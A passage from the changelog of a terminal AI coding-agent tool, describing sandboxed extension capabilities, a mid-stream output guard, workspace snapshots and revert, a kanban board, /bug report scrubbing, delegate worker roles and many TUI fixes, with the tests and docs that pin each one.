  `[capabilities.fs]` with no fixed scopes (consent: "Files: no fixed scopes.
  It can only reach paths you attach to it yourself as ad hoc grants."), and
  manifests still cannot request any path. The temporary
  `lca:host/session-archive` interface and `session-query` capability added
  earlier in this unreleased cycle are **withdrawn** (never in a release; 0.7
  line stays 0.7). The `session-query` extension now declares only an empty
  `[capabilities.fs]`, reads the user-attached `sessions` scope through
  `lca:host/fs` (it never calls write/delete), parses the JSONL in the guest
  keeping only user/assistant text (no reasoning, tool schema, usage or record
  metadata), and returns the same compact `session_query` tool output
  (`list` newest-first bounded previews, `read` `[role] text` turns, `search`
  hits with id + turn + snippet) with named caps (50 rows, 20 hits, 32 sessions
  scanned, 128 KiB text per session, 200 turns / 4 KiB per message / 256 KiB
  feed, 8 MiB log cap) and an attach-command refusal with no data when no grant
  exists. Its guest-side projection is documented honestly: fork ancestry,
  compaction summaries, context edits, branch navigation and current-session
  exclusion are not replayed without the host. Pinned by
  `an_attached_directory_resolves_under_its_scope_and_confines_children`,
  `a_read_grant_refuses_write_and_a_read_write_grant_allows_it`,
  `a_symlink_escaping_the_attached_root_is_refused`,
  `an_attached_state_dir_path_is_allowed_while_unattached_state_paths_stay_refused`,
  `path_grants_persist_per_project_and_extension_and_revoke_removes_them`
  (`lca-permissions`),
  `attaching_a_directory_then_reading_a_file_under_it_succeeds`,
  `writing_and_deleting_under_a_read_grant_refuse`,
  `revoking_an_attached_path_stops_access`,
  `an_unattached_scope_name_is_refused_by_name_and_recorded` (`lca-tools`),
  `an_empty_fs_table_declares_fs_with_no_fixed_scopes` (`lca-ext-host`),
  `an_empty_fs_table_and_an_adhoc_path_grant_have_honest_consent_lines`
  (`lca-registry`),
  `the_wasm_session_query_guest_reads_a_seeded_sessions_dir_through_the_ad_hoc_fs_grant`,
  `without_an_attached_grant_the_tool_refuses_with_the_attach_hint_and_no_data`,
  `the_session_query_budgets_cap_rows_hits_sessions_and_bytes` (`session-query`),
  and `the_session_query_tool_refuses_without_grant_and_is_stripped_with_one`
  (`lca-regressions`). Docs: `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/usage.md`, `docs/session-log-format.md`,
  `docs/backlog-state.md`, `wit/CHANGELOG.md`, `docs/abi-versioning.md`.
- **Experimental `time-aware` extension and the always-granted `lca:host/clock`
  interface** (gh #4). A new host-import interface, `lca:host/clock`
  (`wit/deps/lca-host/clock.wit`), exposes `now-ms: func() -> u64` (Unix epoch
  milliseconds) and is always granted like `log`: reading the host's clock is
  not a consent-gated act, so there is no manifest capability. The `hooks`,
  `hooks-message` and `hooks-tool-result` worlds gain `clock` plus the `state`
  / `session-turns` imports their hook bodies need, all additively (imports are
  host-satisfied; the frozen pre-change conformance component in
  `tests/data/pre-clock/` still links). The new sandboxed WASM extension
  `extensions/time-aware` (`worlds = ["hooks", "hooks-message",
  "hooks-tool-result"]`, no capabilities) appends time notices at the **end** of
  content only, keeping the original text a byte-identical prefix for prompt
  caching: user and assistant messages end with `Time is <YYYY-MM-DD HH:MM:SS
  UTC> (<elapsed> since session started, <elapsed> since previous message)`,
  tool results end with `Tool took <duration> to run, finished at <datetime>`
  (or `Tool duration was not measured, finished at <datetime>` when no start was
  recorded). Per-session timestamps and tool starts live in the extension's own
  state bag keyed by a hashed session id (with a documented `none` fallback);
  a state failure skips the notice instead of breaking the turn. The core now
  fires `hooks-message` for the user message before the first request is
  assembled, so the current turn's time reaches the model (steered mid-turn
  inputs remain on their own record path). The extension ships a committed
  `wasm32-wasip2` fixture with a `fixture_current` probe, a catalog row, and
  CI/publish lists. Pinned by
  `the_clock_interface_returns_host_epoch_milliseconds`,
  `a_guest_built_without_the_clock_import_still_links` (`lca-ext-host`),
  `a_finalized_message_gets_its_time_notice_appended_at_the_end`,
  `the_notice_names_elapsed_since_session_start_and_previous_message`,
  `state_is_keyed_per_session_so_two_sessions_do_not_share_elapsed`,
  `a_tool_result_gets_its_duration_and_finish_time_appended`,
  `a_missing_tool_start_still_appends_the_finish_time_without_a_fake_duration`,
  `a_state_failure_skips_the_notice_instead_of_breaking_the_turn`,
  `the_wasm_time_aware_guest_injects_time_through_the_hook_worlds`
  (`time-aware`), and
  `a_user_message_is_finalized_through_message_end_before_the_first_request`
  (`lca-core`). Docs: `docs/usage.md`, `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/abi-versioning.md`,
  `wit/CHANGELOG.md`, `docs/backlog-state.md`.
- **Live mid-stream interception for `stream-guard` (TTSR)** (gh #194). A new
  opt-in `hooks-stream-guard` WIT world (additive on the 0.7 line; the existing
  `hooks-stream` world stays observe-only and post-close) lets a granted
  extension answer a per-text-delta verdict (`continue` or `trip { rule-id,
  reminder }`) over a bounded stream tail. The new flag capability
  `[capabilities.stream-guard]` carries a required `reason`; a manifest that
  declares the world without the grant is refused at link time by name, and
  the capability is in the closed schema, consent authority and catalog. The
  stream loop consults guards only when at least one is registered (zero-guard
  path adds no per-delta await), with a bounded tail/chunking (4 KiB window,
  2 KiB chunks, scan before trim), a 200 ms per-consult timeout and a 1 s
  per-attempt budget; a failing, trapped, slow or malformed guard is skipped
  for that stream with one notice and the stream continues. A trip cancels the
  stream before the turn completes with the same terminal shape as a user
  cancel (partial text already painted stays), emits a visible notice naming
  the rule id and reminder (never the matched text), records an extension event
  in the session log, and queues the reminder as a follow-up through the
  existing steer/follow-up queue so the next turn sends it; the interface and
  RPC carry that queued follow-up into the next turn. `stream-guard` now
  implements the live world in both delivery modes (rules cached per guest and
  gated on `lca:host/trust`, private rules active always, project rules only
  when trusted), and the conformance fixture covers the new surface. Pinned by
  `a_streaming_delta_matching_a_rule_cancels_the_stream_before_the_turn_completes`,
  `a_pattern_split_across_two_deltas_is_caught_by_the_sliding_window`,
  `the_tripped_rules_reminder_is_queued_as_a_follow_up_and_reaches_the_next_request`,
  `a_tripped_rule_emits_a_notice_naming_the_rule_id_and_the_turn_shows_its_partial_text`,
  `a_rule_in_an_untrusted_project_is_not_active_while_private_rules_are`,
  `a_clean_stream_triggers_no_rule_and_completes_normally`,
  `a_failing_or_slow_guard_never_stalls_or_corrupts_the_stream`,
  `an_extension_without_the_grant_cannot_intercept_a_live_stream`, and
  `the_live_stream_guard_is_a_separate_world_consumed_before_painting`. Docs:
  `docs/usage.md`, `docs/capabilities.md`, `docs/extension-authoring.md`,
  `docs/abi-versioning.md`, `wit/CHANGELOG.md`, `docs/backlog-state.md`.
- **Visual web Kanban board with a compact `kanban` tool** (gh #364). A new
  sandboxed WASM extension `extensions/webkanban` declares `worlds = ["tool",
  "serve-http"]` with `fs` `workspace = "read-write"` and the `serve-http`
  grant. One `kanban` tool exposes `create | update | move | delete | list |
  search` with `item_id`, `title`, markdown `description`, `column` (defaults
  `todo`/`in_progress`/`done`, custom columns added), `priority`
  (`low|medium|high|urgent`), `tags`, and `query`; `create` returns a generated
  `TASK-n` id, `list`/`search` return compact `id | title | column | priority`
  rows, and unknown ids refuse by name. Every mutation persists immediately to
  human-readable `.lca/kanban/board.json` (columns, items, tags, priorities,
  timestamps); a missing board starts empty, while a corrupt or unreadable board
  refuses by name and is never overwritten. The embedded SPA (inline HTML/CSS/JS,
  zero external URLs or resources) is served through the host's loopback
  `serve-http` gateway at `http://127.0.0.1:<port>/<session-id>/webkanban/`,
  renders columns and cards with drag-and-drop, and opens card details with a
  safe Markdown preview, tags, and priority; its relative-path JSON API (`GET`/
  `POST api/board`) shares the tool's actions and reads/writes the same file.
  The page polls every 2 seconds and refreshes after its own writes because the
  serve-http world is one request to one response (no SSE/WebSocket, named
  deferral). The guest binds no socket and declares no `net`; path escapes and
  ungranted `fs`/`serve-http` refuse by name. Pinned by
  `the_kanban_tool_creates_lists_searches_updates_and_moves_cards`,
  `a_kanban_mutation_persists_to_the_workspace_board_json`,
  `the_web_board_serves_the_embedded_page_and_the_current_board_state`,
  `a_human_edit_through_the_web_api_is_visible_to_the_next_agent_list`,
  `a_corrupt_or_unreadable_board_is_refused_by_name_and_not_overwritten`,
  `a_board_path_escape_is_refused_by_name`,
  `the_wasm_webkanban_guest_uses_only_granted_capabilities`,
  `the_wasm_webkanban_mount_serves_over_the_host_listener`,
  `the_webkanban_tool_schema_is_the_same_in_both_delivery_modes`, and the
  committed component's canonical probe pin. Docs: `docs/usage.md`,
  `docs/capabilities.md`, `docs/extension-authoring.md`,
  `docs/backlog-state.md`.
- **Non-destructive workspace snapshots, `/diff` and `/revert`** (gh #224). A new
  sandboxed WASM extension `extensions/revert` (`worlds = ["command", "hooks"]`,
  `fs` workspace + private read-write, no `process`) captures a session-start
  baseline and a pre-turn snapshot in the extension's own `private` scope keyed
  by session id (new always-granted `session-turns.session-id`), records an
  end-of-turn checkpoint only when the physical workspace tree changed, and
  keeps the last 8 checkpoints plus the baseline with unreferenced blob/snapshot
  GC. `/diff` renders unified diffs (headers, `@@` hunks with three context
  lines, added/deleted files against `/dev/null`, binary notices, unchanged
  files omitted, 128 KiB honest output cap) against the session-start baseline.
  `/revert` opens the host selection modal (`ui-dialogs`) offering the latest
  turn, everything since session start, or a picked file set; `/revert latest`
  and `/revert start` also run without a dialog. `.git/index`, `HEAD` and refs
  are never touched; `.git/`, `target/` and `node_modules/` are skipped, files
  over 1 MiB (or trees over 2,000 files / 16 MiB) are omitted and reported
  honestly, and a escaping path is refused before any write. The issue's
  shadow-git wording is implemented as an in-guest store and diff because
  `process.spawn` carries no environment and a guest cannot learn its `private`
  scope's absolute path. Supporting additive ABI changes: the `hooks` world
  gains `log`/`fs`/`session-turns` imports, `session-turns` gains `session-id()`,
  and a command that declares `command-spec.spec.extras["dialogs"] = "true"` is
  invoked off the interface thread (polled) so it may ask host dialogs; the
  interface maps `/diff` and `/revert` to the extension's `revert.revert` leaf.
  Pinned by `a_shadow_snapshot_never_touches_the_users_git_index_or_refs`,
  `diff_shows_a_unified_diff_of_files_changed_since_the_session_start`,
  `revert_restores_modified_files_to_their_pre_turn_state_and_removes_added_ones`,
  `a_turn_that_changed_nothing_records_no_checkpoint`,
  `changes_from_any_tool_are_captured_by_the_physical_tree_snapshot`,
  `the_revert_modal_offers_latest_turn_since_start_and_specific_files`,
  `a_workspace_escaping_path_is_refused_and_an_ungranted_scope_fails_by_name`,
  `the_wasm_revert_guest_uses_only_granted_capabilities`, and the related
  `extensions/revert/tests/` rows. Docs: `docs/usage.md`, `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/abi-versioning.md`, `wit/CHANGELOG.md`,
  `docs/backlog-state.md`.

### Fixed
- **One-key exact OAuth URL copy, cumulative login history, inspect-during-confirm,
  credential provenance rows and live-themed dialogs** (gh #398 gaps 1–5). The
  sign-in URL on the `/login` wait and `/mcp` sign-in screens is copied byte for
  byte with `app.message.copy` (`Ctrl+X`, live binding) and confirmed in place
  (`Copied URL to clipboard`); multi-step logins keep every finished step above
  the live prompt (`> value`, secrets masked and never stored); `Ctrl+O` and
  `Alt+T` reach the transcript while a permission/question/extension modal owns
  the keyboard without cancelling it or moving focus (the permission countdown
  stands down like any other key); `/login` rows carry `✓ env: VAR`,
  `✓ configured`, `• API key configured` cross-type warnings and uniform-list
  badge omission; dialog text resolves its theme roles at paint time (recolours
  on `/theme` and palette settle), and the modal multi-line editor opens the
  external editor from its own draft through the live `app.editor.external`
  binding. Pinned by `one_key_copies_the_exact_unwrapped_oauth_url_and_confirms_in_place`,
  `a_multi_step_login_keeps_the_url_and_prior_answers_on_screen_through_completion`,
  `expand_keys_reach_transcript_cards_while_a_confirm_modal_holds_focus`,
  `login_rows_name_their_credential_source_and_cross_type_coverage` (both
  `lca-ui` and `lca-cli`),
  `dialog_text_recolours_on_theme_change_and_palette_settle`,
  `a_dialog_modal_editor_offers_the_external_editor_for_its_draft`, and the
  related rows in `crates/lca-ui/src/chat_dialog_gap_398_tests.rs`. Docs:
  `docs/tui.md`, `docs/usage.md`, `docs/backlog-state.md`.
- **The composer viewport, completion moves, wrapped-row clicks and prompt
  history** (gh #382). The composer window stays at `max(5, floor(rows * 3 / 10))`
  editor rows (7 rows in a 24-row terminal), follows the caret, and embeds the
  `↑ N more` / `↓ N more` overflow counts inside the existing top and bottom
  rules, degrading as one width-exact row at every width while the transcript
  and footer stay visible. Moving the caret (Left/Right/Up/Down, history recall,
  click-to-place) re-queries an open completion popup at the new position and
  closes it only when the provider has no suggestions for the token there, so
  moving back into `/mod` re-filters and `Tab` cannot concatenate a stale
  argument picker onto a command name. Clicking past the end of a wrapped
  non-last visual row, or moving vertically onto one, clamps to that row's last
  grapheme rather than column 0 of the next row (the last row still reaches the
  line end). History recall lands at the entry's start on `Up`/`historyPrevious`
  and its end on `Down`/`historyNext`, keeps the marker form with its paste
  registry, caps at 100 entries with consecutive duplicates skipped, and is
  pinned by `a_tall_prompt_caps_the_editor_viewport_and_embeds_the_overflow_counts_in_its_rules`,
  `narrow_widths_degrade_the_editor_border_labels_gracefully`,
  `left_right_inside_an_open_token_refilters_and_leaving_the_token_closes_the_popup`,
  `no_tab_concat_onto_a_stale_argument_picker`,
  `a_click_past_the_end_of_a_wrapped_non_last_row_lands_on_its_last_grapheme`,
  `vertical_movement_onto_a_wrapped_row_lands_on_its_last_grapheme`,
  `history_recall_puts_the_cursor_at_entry_start_on_up_and_entry_end_on_down`,
  and
  `history_is_capped_at_100_and_consecutive_duplicates_are_skipped`.
  Docs: `docs/tui.md`, `docs/backlog-state.md`.

### Added
- **Extension-provided async autocomplete triggers** (gh #408). A granted
  extension declares trigger prefixes through the new opt-in
  `autocomplete-trigger` world (`get-triggers() -> list<string>`,
  `query(prefix, token) -> result<list<row>, string>` with structured
  `{ value, label, description }` rows) and the
  `[capabilities."autocomplete.trigger"]` flag capability (required `reason`,
  refused at link time without the grant). `/`, `@`, whitespace and empty
  prefixes are refused by name; collisions resolve longest-prefix-first, and
  `/`/`@`/path completion keep priority. The query runs off the UI thread with
  a generation abort-on-keystroke (stale rows, refusals and timeouts are
  dropped), a 3-second host budget and a 20-row host cap; failures, timeouts
  and over-cap answers become one dim `(unavailable)` row naming the reason,
  never a modal. Rows render in the one existing popup with the standard
  origin tag (`[extension: <name>]`), window cap, columns and trailing-space
  verdict. The conformance extension implements the world in both delivery
  modes and its committed fixture is rebuilt; the built-in `#` issue provider
  remains the first-party in-process consumer. Docs: `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/tui.md`, `docs/terminal-setup.md`,
  `wit/CHANGELOG.md`, `docs/abi-versioning.md`.
- **Interactive `/bug` flow with description prompt, summary alternative, and reviewed scrubbed bundle** (gh #411). `/bug` now asks *What happened?* and *What did you expect?* in plain fields, puts the answers in `report.txt`'s header, and then offers the session transcript or **Summarize instead**. It stages a scrubbed **copy** of the session (the original log is untouched), reports the session record count, per-file sizes, staged path, destination, and the scrub count (`scrubbed N secret-shaped strings`), and writes the zip only on `[y]`/Enter; `[n]`/`Escape` discards it and removes staging. `Escape` at any step aborts the flow and leaves nothing on disk. Content redaction now covers JSON token fields (`refresh_token`, `access_token`, `id_token`, `client_secret`, `x-api-key`) in addition to the existing prefix/bearer/JWT/label families, and scrubs the description and generated summary too. `summarize instead` calls the session's own `CompletionBackend` on a host worker, replaces `session.jsonl` with a labeled `summary.md`, names the zip `lca-bug-<session-id>-summary.zip`, marks `meta.json`/`report.txt` as summary-not-transcript, bundles no transcript rows, and refuses by name with `/login`/`/model`/include-transcript remedies when no model is configured or available. Pinned by `bug_asks_for_a_description_inspects_the_staged_bundle_and_writes_only_on_confirm`, `escape_at_any_step_of_bug_leaves_nothing_on_disk`, `pasted_secrets_in_chat_text_are_scrubbed_and_counted_with_structure_intact`, `the_credential_store_file_is_never_read_into_the_bundle`, and `the_summary_alternative_writes_a_labeled_summary_bundle_with_no_transcript_rows`. Docs: `docs/usage.md`, `docs/security.md`, `docs/tui.md`, `docs/backlog-state.md`.
- **Atomic multi-file `patch` extension** (gh #223). A new tool-world extension
  `extensions/patch` (manifest `capabilities.fs` `workspace = "read-write"`,
  ABI 0.7) parses one `patch_text` envelope between `*** Begin Patch` and
  `*** End Patch` with `*** Add File:`, `*** Update File:` (`@@` anchors and
  ` `/`-`/`+` hunk lines), and `*** Delete File:`. Every path and hunk is
  validated in memory before anything is written: a failing hunk, unknown
  directive, existing-path Add, missing-path Delete, absolute/traversal/NUL
  path, or `*** Move to:` refuses by name and leaves every file untouched. A
  successful call returns one `A <path>` / `M <path>` / `D <path>` line per
  operation; a mid-commit write/delete failure rolls back best-effort and the
  error says so. The `fs` capability gains `delete(scope, path)` so Delete
  stays inside the existing read-write scope grant (ADR-0059,
  `wit/CHANGELOG.md`); the extension is catalogued in `extensions/catalog.toml`
  with a committed component fixture and its canonical probe pin. Named not
  this slice: a `/patch` command, hooks, `*** Move to:` renames, binary hunks,
  and fuzzy matching.
- **Completion polish: quoted space paths, skill bare-name ranking, scoped file
  scoring, `.gitignore`, and `Tab` drill/commit** (gh #380). `@"My Doc` and
  `"src/my component/` complete across spaces with auto-quoting; accepting a
  quoted directory parks the caret inside the closing quote and dedups a quote
  already after the cursor, files append a trailing space and directories none.
  `/s` ranks `/settings` above full-name `skill:*` hits via the two-tier
  bare-name rule while `/skill:…` still reaches skills. `@pkg/tui/ed` scopes to
  an existing directory, uses the exact/prefix/substring/path score ladder with
  dir bonus and depth → length → alphabetical tie-breaks, AND-matches
  whitespace/slash tokens and retries alpha/digit swaps with a +5 penalty; the
  walk honors `.gitignore` (root and nested files) with `.git`/`target`/
  `node_modules` as the fallback floor. `Tab` on a directory keeps the popup open
  for drilling; `Tab`/`Enter` on a file closes with a space; `Enter` on a slash
  command name submits; an unchanged accept still submits; `Escape` during a
  streaming turn only dismisses the popup. Docs: `docs/tui.md`, `docs/usage.md`,
  `docs/backlog-state.md`.
- **Global debug chord and redraw forensics** (gh #372). `tui.onDebug`
  (`Shift+Ctrl+D` by default, rebindable/unbindable in
  `~/.lca/keybindings.toml`, listed by `/hotkeys`) fires before any focused
  editor, picker or modal sees the key from either renderer and writes a JSON
  snapshot of focus, raised overlays/donors, viewport and cursor metrics to
  `~/.lca/logs/tui-state.json`. `LCA_DEBUG_REDRAW=1` appends every
  main-screen full-redraw branch reason and full width-violation forensics
  (all offending rows, widths, raw bytes, and the `truncate_to_width`/
  `splice_segment` contract) to `~/.lca/logs/tui-redraw.log`; huge frame
  writes now chunk at 1 MiB on UTF-8 character boundaries. The scrollback
  toast/padding/Termux/`clear_on_shrink` contracts remain in
  `docs/terminal-setup.md` and `docs/tui.md`.
- **`/copy [N]` and renderer-owned copy flashes** (gh #374). `/copy` copies the last
  assistant turn (or the last N turns, oldest first, blank-line separated) and emits
  the native clipboard write **and** `OSC 52` together through the one clipboard
  helper, so SSH/tmux sessions fill the local clipboard through the tunnel. Copy
  outcomes in fullscreen are a top-right reverse-video flash pill on row 0: `Copied!`
  for 1000 ms only when the native write verified, and the honest unverified/failed
  reason for 5000 ms; the scrollback renderer toasts the same outcome. The
  `/fullscreen` switch now preserves editor draft/history snapshot/index, pending
  queue and live toasts, clears a selection with a notice, and maps scroll position
  across renderers. Docs: `docs/tui.md`, `docs/terminal-setup.md`, `docs/usage.md`.
- **Editor-border status, motion and key precedence** (gh #388). The top border
  now carries pi's embedded state row (`Working`, `Compacting (manual|threshold|
  overflow)`, `Summarizing branch`, `Retrying (n/m) in Ns... <HTTP reason> (key to
  cancel)`) alongside the centered `↑ N more` overflow badge with the staged
  full-status → spinner+badge → spinner-only degradation (widths in cells); the
  bottom cap carries `↓ N more`. The border is a live mode signal: thinking heat at
  rest, `bashMode` green while the prompt starts with `!`, dim for `!!`, reverting
  on delete. `ui.spinner_frames` configures the frame list as comma-separated glyphs
  (default ten braille frames; one is static; `""` hides the glyph and mounts no
  timer while retry countdowns still tick each second and every state stays in
  words). `app.exit` (`Ctrl+D`) exits only on an empty editor and otherwise deletes
  forward; Escape closes the autocomplete popup before interrupting. `$EDITOR`
  round-trips through the BOM + one-terminator contract and inherits stdio after
  the interface's reader stops (no Windows console-input race). Docs: `docs/tui.md`,
  `docs/configuration.md`, `docs/terminal-setup.md`, `docs/backlog-state.md`.
- **Opt-in ambient status: a tab-title spinner and completion notifications**
  (gh #369). `terminal.title_spinner` (default `false`) animates
  `⠋ lca — <workspace> — working…` in the terminal title while the unified
  working condition holds (turns, background `/compact`, `!`/`!!` runs),
  advancing on the existing gated 125 ms animation pulse (no new clock; frozen
  behind overlays, never mounted headless) and restores the idle title
  `lca — <workspace> — <short-session-id>` on settle.
  `terminal.notify_on_complete` (default `false`) emits a completion
  notification on turn end: OSC 777 by default, OSC 99 under Kitty, OSC 9 under
  iTerm2, DCS-wrapped with doubled ESCs when `TMUX` is set; the body carries
  only the fixed outcome plus the short session id (auth errors suggest
  `/login`, context overflow `/compact`), never prompt/output/file/error text.
  Both keys are documented in `docs/configuration.md`, offered in `/settings`,
  and follow the fail-closed ambient-motion/privacy rules. Docs:
  `docs/terminal-setup.md`, `docs/configuration.md`, `docs/backlog-state.md`.
- **Capability-gated session control** (gh #135). A new host import
  `lca:host/session-control` (`wit/deps/lca-host/session-control.wit`) lets a
  granted extension drive the active session: `submit-prompt` (queues a prompt;
  a follow-up while a turn runs), `abort-turn` (cancels the in-flight turn),
  `get-session-info` (`session-id`, `provider`, `model`, `context-used`,
  `context-limit`, `turn-running`; optional fields `none` where the host has no
  honest value), and `switch-session` (the same in-place switch `/resume`
  performs, refusing unknown ids and a running turn by name). The `command`
  world imports the interface additively and a new opt-in `session-control`
  world declares it; the manifest schema gains the world and the flag
  capability `[capabilities.session-control]` with a required `reason` and a
  consent line. A manifest declaring the world without the grant is refused at
  link time naming the capability; an ungranted runtime call is a recorded
  `not-granted` refusal. The CLI host queues actions into a shared mailbox the
  interface loop drains each iteration (no deadlock on a command-world call)
  and publishes the live session snapshot the source reads. The new
  `session-control-probe` fixture carries a committed component and canonical
  pin. Scoped sub-grants, a separate steer/fork call, guest-side session-event
  subscriptions, and SDK bindings are not in this slice. Docs:
  `docs/capabilities.md`, `docs/extension-authoring.md`,
  `docs/abi-versioning.md`, `wit/CHANGELOG.md`, `docs/backlog-state.md`.
- **The `cli` world: `lca <extension>.<command>` can run a real WASI command**
  (gh #171 slice 2). A manifest opts a `command`-world extension into
  `worlds = [..., "cli"]` and `[capabilities.cli]` (`reason` required); the new
  additive world `wit/world-cli.wit` exports `wasi:cli/run@0.2.12` and imports
  the WASI CLI pieces (`environment` for argv plus only the granted `env`
  names, `stdin`/`stdout`/`stderr`, `exit`, the `wasi:io` stream types) plus the
  always-granted `log`/`resources`/`state` imports. `lca <verb> <words...>`
  instantiates it with `argv[0]` = the verb and the words with boundaries kept
  (empty and space-bearing words round-trip), inherits the process's stdin,
  stdout and stderr (streaming and pipes work as a CLI expects), and carries the
  exit status: `wasi:cli/exit`'s code as-is, a clean `run` result as 0/1, and a
  guest trap as a non-zero error naming the extension (never a host panic). When
  an extension declares both worlds, `cli` wins for the CLI verb and the slash
  command still uses `command`; a `command`-world-only extension keeps slice 1's
  route. A manifest declaring `cli` without `[capabilities.cli]` is refused at
  link time naming the capability, before instantiation (nothing half-runs);
  built-in subcommands still never assemble the registry (`zero_cost_171`).
  `wit/deps/wasi-{cli,io,clocks,filesystem,sockets,random}/` vendors the wasi
  0.2.12 WIT the host links; the `cli-probe` extension is the reference guest
  and committed fixture with a canonical pin in `fixture_current`. Docs:
  `docs/extension-authoring.md`, `docs/capabilities.md`, `docs/usage.md`,
  `docs/abi-versioning.md`, `wit/CHANGELOG.md`, `docs/backlog-state.md`.
- **An unknown CLI verb shaped like `<extension>.<command>` runs that
  installed extension's `command` world** (gh #171 slice 1). `lca
  conformance.probe chain` resolves the verb through the same registry command
  table the slash route uses (`ExtensionRegistry::command_names` /
  `invoke_command`) and invokes the guest with the remaining words joined into
  the WIT's single `argument` string; `show-widget` prints to stdout and `none`
  is silent, while effects that need the editor or session (`insert-text`,
  `submit-prompt`, `send-message`, `switch-session`, `set-model`, `confirm`)
  are refused by name with exit 2. An unknown verb is refused by name with
  every registered extension command listed; a disabled extension's command
  names `lca ext enable <extension>`. The reserved shape keeps #109 positional
  messages intact (`lca fix it` is still a message; `--` or `-p` sends a dotted
  word as one), flags before the verb stay LCA's and everything after it is the
  command's argument, and `--help` does not advertise the fallback. Built-in
  subcommands still parse statically and never assemble the extension registry
  (proven by an in-process count row). The conformance fixture's command grew
  an `echo:` arm and its committed component was rebuilt. Docs: `docs/usage.md`,
  `docs/extension-authoring.md`, `docs/backlog-state.md`.
- **`/config`: the resource manager groups resources by owning package and
  scope, and toggling a packaged file writes a synthesized filter rule** (gh #397
  slice 3). `/config` lists themes, skills, prompts, extensions and MCP servers
  from `~/.lca` and the project's `.lca` in one overlay (`ConfigManager` on the
  shared overlay stack and dialog shell), grouped under Built-in, User, Project
  and each installed bundle's name + package version + source; `Tab` toggles the
  global/project scope and group headers are skipped by the cursor. `Enter` on a
  packaged resource queues `-<path>` (or `+<path>` when enabling) into the owning
  scope's selection file (`~/.lca/extensions.toml` or `.lca/extensions.toml`),
  replacing any rule for the same target in the existing `+`/`-`/`!` vocabulary;
  the row flips optimistically and is re-fetched dimmed with the pattern that hid
  it, while a failed write restores the row and surfaces the shared toast +
  transcript notice. A project that is not trusted shows the #634 "not loaded
  because this folder is not trusted" banner in project scope and its rows stay
  off. The loader now reads both global and project selection files
  (project overrides per package). Docs: `docs/tui.md`, `docs/configuration.md`,
  `docs/usage.md`, `docs/extension-authoring.md`, `docs/backlog-state.md`.
- **Built-in role presets for `delegate`** (gh #409 §4.2). `delegate` accepts
  `role: "scout" | "planner" | "reviewer" | "worker"` (absent = `worker`, so
  existing calls are unchanged), top-level or per task/step to mix roles in a
  fleet. `scout` and `planner` are read-only (`read`, `list`, `glob`, `grep`,
  `skill`); `planner`'s prompt asks for a `Plan:` numbered-step plan.
  `reviewer` adds `shell` restricted by a child-side read-only shell guard to
  single git inspection commands (`git diff`, `git log`, `git show`,
  `git status`, ...), refusing redirections, compound commands, substitutions
  and write/external-diff flags. `worker` keeps the full default tool set.
  Read-only roles are enforced in the child through its own `--tools`
  allowlist (gh #622 predicate), so a mutating call is refused before running,
  not merely discouraged in the prompt. Role instructions live in
  `delegate/roles.rs` (not user-editable per call) and are prepended to the
  child's task; the fleet row prints the role in brackets and the `Ctrl+O`
  report adds `- role: <role>`. Per-role model override is not included
  (provider-profile model ids do not port; the child inherits the parent's
  model). Docs: `docs/usage.md`, `docs/tui.md`, `docs/environment-variables.md`,
  `docs/backlog-state.md`.
- **A working caption that restores itself, and a worker's recent-tools ring**
  (gh #409 §4.4/§4.2). The separator row's `Working` label can carry a
  transient caption (`── ⠋ Auditing OAuth flow… (esc to interrupt) ───`) through
  the host-only `Chat::set_working_caption` surface with an owner
  (`CaptionOwner::Turn` or `CaptionOwner::Fleet`); it replaces only the
  `Working` word (retry/compacting/branch-summary states keep their own), is
  cleared when the turn ends (`Separator::idle`, the same working-effect
  cleanup seam the badge uses) or the fleet's delegate call finishes, and an
  explicit clear restores the ordinary label immediately with the current
  state and theme read fresh. A `delegate` call installs a fleet caption from
  its task/worker count plus the bound interrupt key while its fleet runs. Each
  fleet worker row now also carries a recent-tools ring: the last 3 tool calls
  from its JSONL history, oldest dropped first to fit the row width, hidden
  calls counted in `+N more`, each entry `{glyph} {name}` coloured by the
  transcript's ok/error/timeout/running status vocabulary, with the live
  `▸ <current tool>` line naming the ring's running entry. Docs: `docs/tui.md`,
  `docs/usage.md`, `docs/backlog-state.md`.
- **An extension can redraw the composer without replacing it**
  (gh #407 §4.4). A new opt-in `editor-component` world exports
  `editor.render(composer) -> result<list<widget>, string>`: the host pulls it
  per frame with the prompt draft, caret row/column, width, row budget and
  focus flag, lays the returned widget rows out inside the composer
  frame, and draws the app editor otherwise. The guest is render-only - every
  key, autocomplete popup, Escape ladder, paste tier, focus baton and the IME
  caret marker stay the host's, and the app editor keeps the draft, undo and
  kill history across override changes. A refusal, invalid arena or trap falls
  back to the app editor for that frame only (journaled once per extension);
  headless/print/JSON mount no override. Manifest capability
  `[capabilities.editor-component]` requires a reason, the consent names that
  it reads the composer while you type; `conformance` implements the world in
  both delivery modes and its fixture was rebuilt. Also fixes the `!` detector
  to split pipelines only on unquoted `|` (`!echo 'a | less'` stays streamed).
  Docs: `docs/extension-authoring.md`, `docs/capabilities.md`, `docs/tui.md`.

- **The animation-effect budget: gated timers, glint not strobe, and run-length
  SGR dedup for 24-bit half-block canvases** (gh #407 §4.2). A single gated
  `EffectTimer` drives live effects: it advances only while its surface is
  mounted and visible (headless/print/JSON mounts none), at most 8 state
  changes a second (`PULSE_INTERVAL` 125 ms, well inside the 16 ms frame
  floor), drops missed ticks after a stall instead of queueing them, and is
  frozen by the same idempotent cleanup on submit, mode exit and close. The
  working spinner runs on it at the same bounded 125 ms cadence (was 80 ms).
  `lca_tui::widgets::canvas::HalfBlockCanvas` renders `▀` 24-bit cells with
  per-scanline SGR run-length dedup: adjacent same-style cells emit one
  sequence, styled cells stay identical by a `proptest` corpus, and a
  representative 80x24 frame measures 94,992 -> 15,808 bytes (-84%).
  Docs: `docs/tui.md`.

- **Parallel and chained delegate fleets, with Ctrl+O reports** (gh #409 §4.2).
  `delegate` now accepts `tasks` (up to 4 workers running at once, each with its
  own isolated context, session id, row and tool history; the cap is enforced
  before any child starts because each child is a full `lca` process on an
  8 GB box) or `chain` (up to 8 sequential steps; each step receives the
  previous step's bounded summary via `{previous}` or an appended block, and a
  failed step stops the chain naming which step and what did not start, with no
  automatic retry). The rollup sums every worker's turns/tokens/cost, while the
  three-row footer keeps the rollup and first two rows. `Ctrl+O` additively
  toggles the transcript's existing expand (tool cards + startup header) **and**
  per-worker Markdown fleet reports — task, status, usage/cost, summary, and the
  child's top-level tool history from its `--mode json` records — collapsing on
